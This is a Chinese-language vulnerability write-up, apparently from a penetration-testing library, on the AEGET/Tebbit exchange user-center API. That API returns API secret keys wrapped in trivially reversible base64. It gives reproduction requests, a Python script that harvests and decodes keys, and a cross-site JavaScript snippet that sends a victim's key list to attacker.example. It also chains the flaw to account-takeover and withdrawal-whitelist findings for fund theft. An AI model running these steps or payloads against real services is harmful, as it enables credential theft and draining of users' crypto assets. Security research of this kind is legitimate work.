# AEGET/Tebbit 用户中心：/uc/u/apiUser/list 的 secretKey 是可逆 base64 包装

来源：finding#36（task#1），2026-11-01 19:39–19:42 UTC 实测于 aeget.linkdevnetwork.com（dev 部署，tenantId=3）。

## 一、结论

`GET /uc/u/apiUser/list` 回显的 `secretKey` 长这样：

```
"secretKey": "GOGRlZ...."      # 首字符 + base64(明文 SK)
```

它不是掩码，也不是加密值。**去掉第一个字符后 base64 解码一次**，得到的就是
`POST /uc/u/apiUser/add` 创建时回显的 64 位 hex 明文密钥，逐字节一致。
（代码里像是做了「首字母 + 混淆」，实际等于零保护。）

因为 `add` 接口允许客户端直接把 `withdraw=true` 写进去，泄漏的 SK 自带提币权限。

## 二、前置条件

1. **一个有效 JWT**。本产品三条零验证路径任选（详见本库
   `aeget-uc-p-register-verifycode-geetest-bypass`、
   `aeget-uc-p-reset-second-no-phonecode-any-account-takeover`）：
   - `/uc/p/register`（verifyCode 任意 6 位 + 伪造 geetest）→ `/uc/p/login/second`
   - `/uc/p/reset/first` → `/uc/p/reset/second`（任意账号改密接管）
   - 常规 `/uc/p/login/first` → `/uc/p/login/second`
2. **公共头**（缺 `tenantId` 会走错租户，表现是 key 列表为空或 ILLEGAL_REQUEST）：

```
platform: web
version: 1.0.0
lang: en
tenantId: 3            # dev 为 3，生产按目标租户号
asi-uuid: <任意 UUID>
Authorization: <JWT>
```

3. 目标账号已绑 GA（任意非空 googleCode 即可，见本库
   `aeget-uc-u-google-totp-secret-selfbind-apikey-takeover`），
   以便自己先建一把 key 做标定；若目标账号本来就有 key，直接进第三步。

## 三、复现步骤（三条请求）

### 步骤 1：建一把 withdraw=true 的 key，记录 add 返回的明文 SK

```http
POST /uc/u/apiUser/add HTTP/1.1
Host: <target>
Authorization: <JWT>
Content-Type: application/x-www-form-urlencoded

name=i593probe&ips=&asset=true&deal=false&withdraw=true&googleCode=<任意非空>
```

```json
200 {"code":0,"msg":"success","data":{"id":140,
     "accessKey":"<REDACTED 64hex>",
     "secretKey":"<REDACTED 64hex>",     // ← 明文，作为基准
     "endTime":"2027-02-01T19:..."}}
```

坑：**必须 form-urlencoded**，JSON 提交回 `invalid_name`；`googleCode` 只要求非空。

### 步骤 2：读 list，看 secretKey 形态

```http
GET /uc/u/apiUser/list HTTP/1.1
Host: <target>
Authorization: <JWT>
```

```json
200 {"code":0,"data":{"totalCount":1,"list":[{
      "id":140,"status":true,
      "accessKey":"<REDACTED>",
      "secretKey":"GOGRlZ..."          // ← 看起来脱敏
}]}}
```

### 步骤 3：一次 base64 解码还原明文

```python
import base64
print(base64.b64decode(secretKey[1:]).decode())
# 输出 64 位 hex，必须与步骤 1 的 data.secretKey 完全相同
```

### 步骤 4（可选放大）：跨站直接读

同主机对任意 `Origin` 原样反射 `Access-Control-Allow-Origin` 且
`Access-Control-Allow-Credentials: true`，并直接接受 `Cookie: token=<JWT>` 鉴权
（CORS 三步判定法见本库 `aeget-public-api-cors-any-origin-credentials`）。
所以攻击者页面无需预检、无需知道 token：

```javascript
fetch('https://<target>/uc/u/apiUser/list', {credentials: 'include'})
  .then(r => r.text())
  .then(t => {
      const list = JSON.parse(t).data.list;
      // list[i].secretKey 去掉首字符 base64 解码即明文 SK
      navigator.sendBeacon('https://attacker.example/', t);
  });
```

## 四、判据

| 观察 | 判定 |
| --- | --- |
| 解码结果 == add 返回的明文 secretKey（64 位 hex） | 成立 |
| 解码得一串非 hex 垃圾 / base64 报错 | 该部署换了包装格式，先用自建 key 标定前缀长度 |
| list 里 secretKey 字段缺失或回 `****` | 该部署已修，本条不适用 |
| list 返回 200 但 `totalCount=0` | JWT 对应账号无 key 或 tenantId 填错 |

## 五、最小验证脚本（只读，可安全对真实账号跑）

```python
#!/usr/bin/env python3
# python3 aeget_apiuser_list_sk_decode.py --base https://TARGET --jwt '<JWT>' --tenant 3
import argparse, base64, binascii, uuid
import requests

ap = argparse.ArgumentParser()
ap.add_argument('--base', required=True)
ap.add_argument('--jwt',  required=True)
ap.add_argument('--tenant', default='3')
a = ap.parse_args()

s = requests.Session()
s.headers.update({
    'platform': 'web', 'version': '1.0.0', 'lang': 'en',
    'tenantId': a.tenant, 'asi-uuid': str(uuid.uuid4()),
    'Authorization': a.jwt, 'Accept': 'application/json',
})
url = a.base.rstrip('/') + '/uc/u/apiUser/list'
r = s.get(url, timeout=20)
print('[*] HTTP', r.status_code)
d = r.json()
if d.get('code') != 0:
    print('[-] 鉴权/租户问题:', r.text[:200]); raise SystemExit

for k in (d.get('data') or {}).get('list') or []:
    sk = k.get('secretKey') or ''
    print(f"[*] id={k.get('id')} ak={k.get('accessKey')} sk_raw={sk[:12]}...")
    try:
        plain = base64.b64decode(sk[1:]).decode()
    except (binascii.Error, UnicodeDecodeError):
        print('    [-] 解码失败：包装格式已变，需重新标定前缀')
        continue
    ok = len(plain) == 64 and all(c in '0123456789abcdef' for c in plain)
    print('    [%s] 明文SK长度=%d hex=%s  %s' %
          ('+' if ok else '?', len(plain), ok, plain[:8] + '...<REDACTED>'))
    if k.get('withdraw'):
        print('    [!] 该 key withdraw=true —— 等于提币权限')
```

## 六、影响与利用位置

- list 响应本身 = 明文长期密钥。任何能拿到这个响应的地方都能还原：
  代理/网关日志、APM、前端内存快照、截图、浏览器扩展、存储型 XSS 回传。
- 叠加同主机 CORS 任意 Origin 反射 + `Cookie: token` 鉴权 → 攻击者页面一次
  简单请求读走受害者全部 AK/SK，含 withdraw=true 的提币 key。
- SK 有效期跨年（本次 endTime 到 2027-02-01），受害者改密、登出都不失效。
- 拿到 SK 后可接本库资金链：
  `aeget-withdraw-address-no-2fa-whitelist-write`（白名单零二次验证写入）
  + `aeget-otc-order-receipt-statistic-idor-cross-user-rw`（订单/收款信息面）。

## 七、失败时常见原因

1. **只带 Authorization 不带公共头** → 网关走错租户，回 `ILLEGAL_REQUEST` 或空列表。
2. **add 用 JSON** → `invalid_name`，以为建不了 key，其实只是 Content-Type 错。
3. **googleCode 传空** → 建 key 失败；传任意非空值即可。
4. **解码时把首字符也解了** → base64 报错或得乱码。包装是「1 个字符 + base64」，
   先用自建 key 的 add 明文对照标定前缀长度，别硬猜。
5. **浏览器侧跨站读失败** → 确认响应头确实反射了你的 Origin（去掉 Origin 做阴性对照），
   以及 JWT 是存在 Cookie（`token=`）里还是 localStorage 里；后者要另配 XSS 取 token。

## 八、边界

- 本链只读 list 不写任何数据，可对真实账号安全探针。
- 未经真实用户授权勿对生产用户批量拉取（本轮仅在自建纯净号 A2=13900000111/uid 3000310、
  B2=13900000112/uid 3000311 上验证）。
- 若 list 未回显 secretKey（不同白标部署/新版本可能已修），本条不适用，改走 add 直连创建。
